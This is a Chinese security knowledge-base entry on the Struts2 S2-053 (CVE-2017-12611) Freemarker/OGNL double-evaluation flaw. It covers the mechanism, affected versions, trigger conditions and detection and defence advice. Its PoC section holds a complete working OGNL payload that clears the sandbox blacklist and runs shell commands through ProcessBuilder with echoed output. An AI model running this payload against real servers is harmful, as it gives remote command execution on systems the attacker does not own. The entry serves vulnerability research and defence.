---
id: web-java-framework-struts2-s2-053-freemarker-double-ognl-rce
title: Struts2 S2-053（CVE-2017-12611）：Freemarker 模板把用户输入解析一次后变表达式、再被 OGNL 二次求值 RCE（payload 末尾须带换行）
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-s2-053-freemarker-double-ognl-eval
tags:
- java
- struts2
- ognl
- freemarker
- rce
- cve-2017-12611
- double-evaluation
cve:
- CVE-2017-12611
severity: critical
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-17'
affected_versions: Struts 2.0.1 - Struts 2.3.33, Struts 2.5 - Struts 2.5.10
verification:
  verified_by: V1341
  verified_at: '2026-12-17T02:07:55+08:00'
  notes: 已对照原文全文核对：Freemarker 一次解析+OGNL 二次求值原理、ProcessBuilder 回显 PoC 逐字符一致、末尾换行与 GET/POST 说明、影响版本 2.0.1-2.3.33/2.5-2.5.10 均与原文一致
url: /docs/web/java/framework/struts2/web-java-framework-struts2-s2-053-freemarker-double-ognl-rce/
draft: false
kb_aliases:
- S2-053
- CVE-2017-12611
- Freemarker OGNL 二次解析
- Struts2 Freemarker RCE
- S2-053 payload
- Freemarker 二次求值
---

## 一句话结论

Struts2 使用 Freemarker 模板引擎时同时允许 OGNL 解析：用户输入先被 Freemarker 模板解析一次、变成表达式文本，随后又被 OGNL 解析第二次（二次求值）；把 OGNL 表达式作为参数值提交（GET/POST 均可，payload 末尾必须带换行），即可经 ProcessBuilder 执行命令并在页面回显。

## 原理

- S2-053（CVE-2017-12611）：Struts2 在使用 Freemarker 模板引擎的时候，同时允许解析 OGNL 表达式。
- 用户输入数据本身不会被 OGNL 解析，但由于被 Freemarker 解析一次后变成表达式，再被 OGNL 解析第二次，导致任意命令执行漏洞。
- 原文 payload 使用沙箱清理写法（2.3.30+/2.5.2+）：`#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS`，`_memberAccess` 存在则覆盖为 `#dm`，否则取 `#context['com.opensymphony.xwork2.ActionContext.container']` 的 `OgnlUtil` 单例，`getExcludedPackageNames().clear()`、`getExcludedClasses().clear()` 后 `#context.setMemberAccess(#dm)`。
- 之后 `#cmd='id'`，按 `@java.lang.System@getProperty('os.name')` 是否含 win 选择 `{'cmd.exe','/c',#cmd}` 或 `{'/bin/bash','-c',#cmd}`，用 `new java.lang.ProcessBuilder(#cmds)` 启动，`@org.apache.commons.io.IOUtils@toString(#process.getInputStream())` 回显。
- 原文强调：payload 最后一个换行一定要带上；有 GET，也有 POST。
- 影响版本（原文）：Struts 2.0.1 - Struts 2.3.33，Struts 2.5 - Struts 2.5.10。

## 触发条件

- 目标为受影响版本的 Struts2，且应用使用 Freemarker 模板并把用户输入交给它渲染。
- 请求参数值进入 Freemarker 渲染路径（GET 或 POST 均可）。
- 沙箱未阻止表达式求值（旧版本无沙箱，或按 payload 清掉黑名单）。

## 利用步骤

1. 找到把用户输入交给 Freemarker 渲染的入口（原文未给出具体 URL，只说明有 GET 也有 POST）。
2. 提交 `%{...}` payload（见 PoC），末尾保留换行。
3. 页面回显命令输出（`IOUtils.toString(#process.getInputStream())`）。

## PoC

```text
%{(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(@org.apache.commons.io.IOUtils@toString(#process.getInputStream()))}
```

（payload 后需保留一个换行；原文未在本库环境复跑。）

## 变体与关联

- 同属 OGNL 二次求值：[[web-java-framework-struts2-s2-059-uibean-id-double-ognl-rce]]、[[web-java-framework-struts2-s2-062-uibean-name-double-ognl-beanmap-sandbox]]。
- 沙箱黑名单清理：[[web-java-framework-struts2-ognl-sandbox-excluded-classes-bypass]]。
- 同系列框架漏洞：[[web-java-framework-struts2-s2-057-namespace-alwaysselectfullnamespace-ognl-rce]]、[[web-java-framework-struts2-s2-045-content-type-ognl-rce]]。
- 边界：应用不使用 Freemarker 或不把用户输入交给它渲染时不可打。

## 检测与防御

- 升级到修复 S2-053 的版本。
- 不要把用户输入直接放入 Freemarker 模板表达式；对 `%{`、`${`、`OgnlContext`、`@` 等特征做过滤。
- 检测：请求参数含 `%{`、`OgnlContext`、`DEFAULT_MEMBER_ACCESS`、`ProcessBuilder`、`IOUtils` 等特征；响应中出现命令输出。
